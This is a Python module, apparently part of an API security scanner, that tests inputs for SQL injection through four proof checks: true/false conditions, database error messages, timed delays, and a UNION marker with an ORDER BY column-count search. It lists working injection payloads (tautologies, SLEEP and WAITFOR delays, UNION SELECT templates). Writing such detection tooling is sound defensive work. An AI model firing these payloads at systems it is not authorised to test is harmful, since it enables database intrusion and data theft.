"""SQL injection: a true and a false condition, a database's own error text, a delay.

FK-INJ001 sends a condition that is always true and one that is always false,
around a value that matches nothing. Proof needs all of: two different unknown
values get the same answer (so the answer does not just follow the input), the
false condition gets that same answer, and the true condition gets a different,
successful one. Text that is searched, echoed or rejected fails one of the three.

FK-INJ002 is capped at "likely": an error from the database shows the input
reached a query, not that the query can be changed.

FK-INJ004 proves it by a UNION: a random marker selected as a row of its own
comes back in the answer. The control sends the same marker on its own and must
not see it reflected, so an application that merely echoes the search term does
not pass. A marker is counted only on a successful (2xx) answer, so an error page
that repeats the request cannot stand in for the marker. It runs only on an input
where a lone quote changes the answer, and finds the query's column count with
ORDER BY (a binary search) before sending a single marker UNION, rather than
trying every breaker and count blind -- each wrong count is a database error, and
on a route that usually works those errors make the scan's throttle back off.
"""

from __future__ import annotations

import re
import secrets
from dataclasses import dataclass, field

import httpx

from engines.api_testing.checks.injection_blind import NO_ANSWER, Env, timing_proof
from engines.api_testing.injection_common import Candidate, allow, fill
from engines.api_testing.proof import ProofTest, Run, Verdict, is_real_success, signature_oracle

CLS = "sqli"
CWE = "CWE-89"
# (always true, always false), appended to a value that matches nothing.
PAIRS = tuple(
    zip(
        allow(CLS, "' OR '1'='1", '" OR "1"="1', " OR 1=1", "' OR '1'='1' -- ", "' OR 1=1-- "),
        allow(CLS, "' AND '1'='2", '" AND "1"="2', " AND 1=2", "' AND '1'='2' -- ", "' AND 1=2-- "),
        strict=True,
    )
)
BREAKERS = allow(CLS, "'", '"', "')")
QUOTES = BREAKERS[:2]
# UNION proof: break out of the quoted (and possibly parenthesised) value, select a marker row
# in every column, and comment the rest. The column count must match the query's, so it is found
# first with ORDER BY (valid up to the column count, an error past it) by a binary search, rather
# than trying every count blind -- each wrong guess is a database error, and on a route that
# usually works those errors make the scan's throttle back off, so fewer of them is much faster.
_UNION_BREAKERS = ("'", "')", "'))", '"', '")', '"))')
MAX_UNION_COLS = (
    20  # the largest column count the search looks for; real UNION injections are well under this
)
_ORDER_BY = {
    brk: f"{brk} ORDER BY {{k}}-- " for brk in _UNION_BREAKERS
}  # {{k}}, not {{n}}: fill() caps n as delay seconds
_UNION_SELECT = {brk: f"{brk} UNION SELECT {{cols}}-- " for brk in _UNION_BREAKERS}
allow(CLS, *_ORDER_BY.values(), *_UNION_SELECT.values())
DELAYS = allow(
    CLS, "' OR SLEEP({n})-- ", "'; WAITFOR DELAY '0:0:{n}'-- ", "' OR pg_sleep({n}) IS NULL-- ",
    " OR SLEEP({n})", "'||(SELECT pg_sleep({n}))||'",
)  # fmt: skip
DB_ERROR = re.compile(
    r"you have an error in your sql syntax|SQLSTATE\[|ORA-\d{5}|unterminated quoted string|SQLITE_ERROR"
    r"|sqlite3\.OperationalError|near \"[^\"]{0,40}\": syntax error|pg_query\(\)|PSQLException"
    r"|Unclosed quotation mark after the character string|quoted string not properly terminated"
    r"|syntax error at or near|com\.mysql\.jdbc|SQLServerException|System\.Data\.SqlClient",
    re.IGNORECASE,
)


def _same(a: httpx.Response, b: httpx.Response, *sent: str) -> bool:
    """Two answers that differ only by the value that was sent."""
    if a.status_code != b.status_code:
        return False
    sizes = [len(_without(r.text, sent)) for r in (a, b)]
    return abs(sizes[0] - sizes[1]) <= max(8, 0.02 * max(sizes))


def _without(text: str, sent: tuple[str, ...]) -> str:
    for value in sent:
        text = text.replace(value, "")
    return text


@dataclass
class _Boolean:
    cand: Candidate
    env: Env
    nothing: str = field(default_factory=lambda: f"zz{secrets.token_hex(5)}")
    reference: httpx.Response | None = None
    chosen: tuple[str, str] | None = None

    async def _ask(self, label: str, value: str):
        resp, step, _ = await self.env.inj.send(label, self.cand.request(value))
        return resp, step

    async def baseline(self) -> Run:
        resp, step = await self._ask("baseline", self.nothing)
        self.reference = resp
        return Run([step], ok=resp is not None, why=NO_ANSWER)

    async def control(self) -> Run:
        other = f"zz{secrets.token_hex(5)}"
        resp, step = await self._ask("control", other)
        if resp is None or self.reference is None:
            return Run([step], ok=False, why=NO_ANSWER)
        follows_input = not _same(self.reference, resp, self.nothing, other)
        return Run([step], verdict=Verdict(follows_input, "signature", "two unknown values, two answers"))

    async def attack(self) -> Run:
        steps = []
        for true_end, false_end in [self.chosen] if self.chosen else PAIRS:
            true_value = self.nothing + fill(CLS, true_end)
            false_value = self.nothing + fill(CLS, false_end)
            yes, step = await self._ask("attack", true_value)
            steps.append(step)
            if (
                yes is None
                or not is_real_success(yes)
                or _same(self.reference, yes, self.nothing, true_value)
            ):
                continue
            no, step = await self._ask("attack", false_value)
            steps.insert(len(steps) - 1, step)  # the proving request stays last, for the reproduction
            if no is not None and _same(self.reference, no, self.nothing, false_value):
                self.chosen = (true_end, false_end)
                detail = f"true condition {true_end!r} changed the answer, false condition did not"
                return Run(steps, verdict=Verdict(True, "signature", detail))
        return Run(steps, verdict=Verdict(False, "signature", "conditions changed nothing"))


def _boolean(cand: Candidate, env: Env) -> ProofTest:
    state = _Boolean(cand, env)
    return ProofTest(
        test_id="FK-INJ001", title=f"SQL injection in '{cand.name}'", cwe=CWE, severity="critical",
        target=cand.template, method=cand.method, baseline=state.baseline, control=state.control,
        attack=state.attack,
        description=(f"The input '{cand.name}' is put into a database query as text. A condition that is always "
                     "true changed the answer, and the same input with a condition that is always false did not."),
    )  # fmt: skip


def _error(cand: Candidate, env: Env) -> ProofTest:
    async def ask(label: str, value: str) -> Run:
        resp, step, _ = await env.inj.send(label, cand.request(value))
        if resp is None:
            return Run([step], ok=False, why=NO_ANSWER)
        return Run([step], verdict=signature_oracle(resp, DB_ERROR))

    async def baseline() -> Run:
        return await ask("baseline", cand.honest)

    async def control() -> Run:
        return await ask("control", cand.honest + "x")

    async def attack() -> Run:
        steps = []
        for breaker in BREAKERS:
            run = await ask("attack", cand.honest + fill(CLS, breaker))
            steps += run.steps
            if run.verdict and run.verdict.passed:
                return Run(steps, verdict=run.verdict)
        return Run(steps, verdict=Verdict(False, "signature", "no database error"))

    return ProofTest(
        test_id="FK-INJ002", title=f"Database error from the input '{cand.name}'", cwe=CWE, severity="high",
        target=cand.template, method=cand.method, baseline=baseline, control=control, attack=attack,
        max_outcome="likely",
        cap_reason="a database error shows that the input reaches a query, not that the query can be changed.",
        description=f"A quote character in '{cand.name}' made the database report a syntax error.",
    )  # fmt: skip


def _delay(cand: Candidate, env: Env) -> ProofTest:
    return timing_proof(
        CLS, cand, env, DELAYS, test_id="FK-INJ003", title=f"Blind SQL injection in '{cand.name}'", cwe=CWE,
        severity="critical",
        description=(f"The input '{cand.name}' is put into a database query as text: asking the database to "
                     "wait made the answer slower by that time, twice, and asking it to wait zero seconds did not."),
    )  # fmt: skip


@dataclass
class _Union:
    cand: Candidate
    env: Env
    marker: str = field(default_factory=lambda: "fkx" + secrets.token_hex(6))
    nothing: str = field(default_factory=lambda: f"zz{secrets.token_hex(3)}")
    chosen: tuple[str, int] | None = None  # the breaker and column count that confirmed, once found

    async def _ask(self, label: str, value: str):
        resp, step, _ = await self.env.inj.send(label, self.cand.request(value))
        return resp, step

    async def baseline(self) -> Run:
        resp, step = await self._ask("baseline", self.cand.honest)
        return Run([step], ok=resp is not None and is_real_success(resp), why=NO_ANSWER)

    async def control(self) -> Run:
        # The marker alone must not come back; an application that echoes the search term would.
        resp, step = await self._ask("control", self.marker)
        reflected = resp is not None and self.marker in (resp.text or "")
        return Run(
            [step],
            verdict=Verdict(reflected, "marker", "the marker was echoed without a query" if reflected
                            else "the marker alone did not come back"),
        )  # fmt: skip

    async def _quote_matters(self, steps: list) -> bool:
        plain, step = await self._ask("attack", self.nothing)
        steps.append(step)
        for quote in QUOTES:
            value = self.nothing + fill(CLS, quote)
            resp, step = await self._ask("attack", value)
            steps.append(step)
            if plain is not None and resp is not None and not _same(plain, resp, value, self.nothing):
                return True
        return False

    async def _order_ok(self, steps: list, brk: str, n: int) -> bool:
        """Whether ``ORDER BY n`` through this breaker leaves a valid query (a real success)."""
        resp, step = await self._ask("attack", self.nothing + fill(CLS, _ORDER_BY[brk], k=n))
        steps.append(step)
        return resp is not None and is_real_success(resp)

    async def _columns(self, steps: list, brk: str) -> int | None:
        """The query's column count through this breaker, or None if it does not break out cleanly.

        ORDER BY is valid up to the column count and an error past it, so a binary search finds the
        count in ~log2(MAX) requests. A breaker that stays inside the string literal keeps every
        ORDER BY valid (no boundary) and is rejected; one that breaks the query invalidly fails at 1.
        """
        if not await self._order_ok(steps, brk, 1):
            return None  # the breaker broke the query (wrong structure): nothing to count
        if await self._order_ok(steps, brk, MAX_UNION_COLS + 1):
            return None  # still valid past the ceiling: the payload never left the string literal
        lo, hi = 1, MAX_UNION_COLS + 1  # ORDER BY lo is valid, ORDER BY hi is not
        while hi - lo > 1:
            mid = (lo + hi) // 2
            if await self._order_ok(steps, brk, mid):
                lo = mid
            else:
                hi = mid
        return lo

    async def _marker_returns(self, steps: list, brk: str, n: int) -> bool:
        cols = ",".join([f"'{self.marker}'"] * n)
        resp, step = await self._ask("attack", self.nothing + fill(CLS, _UNION_SELECT[brk], cols=cols))
        steps.append(step)
        return resp is not None and is_real_success(resp) and self.marker in (resp.text or "")

    async def attack(self) -> Run:
        steps: list = []
        if self.chosen:
            brk, n = self.chosen
            ok = await self._marker_returns(steps, brk, n)
            return Run(
                steps,
                verdict=Verdict(
                    ok,
                    "marker",
                    "a UNION row carried the marker into the answer"
                    if ok
                    else "the cached UNION no longer returns the marker",
                ),
            )
        if not await self._quote_matters(steps):
            return Run(steps, verdict=Verdict(False, "marker", "a quote did not change the answer"))
        for brk in _UNION_BREAKERS:
            n = await self._columns(steps, brk)
            if n is not None and await self._marker_returns(steps, brk, n):
                self.chosen = (brk, n)
                return Run(
                    steps, verdict=Verdict(True, "marker", "a UNION row carried the marker into the answer")
                )
        return Run(steps, verdict=Verdict(False, "marker", "no UNION returned the marker"))


def _union(cand: Candidate, env: Env) -> ProofTest:
    state = _Union(cand, env)
    return ProofTest(
        test_id="FK-INJ004", title=f"SQL injection (UNION) in '{cand.name}'", cwe=CWE, severity="critical",
        target=cand.template, method=cand.method, baseline=state.baseline, control=state.control,
        attack=state.attack,
        description=(f"The input '{cand.name}' is put into a database query as text. A UNION that selects a "
                     "random marker returned that marker in the answer, and the marker sent on its own did not."),
    )  # fmt: skip


def applies(cand: Candidate) -> bool:
    return True


def build(cand: Candidate, env: Env) -> list[ProofTest]:
    return [_boolean(cand, env), _union(cand, env), _error(cand, env), _delay(cand, env)]
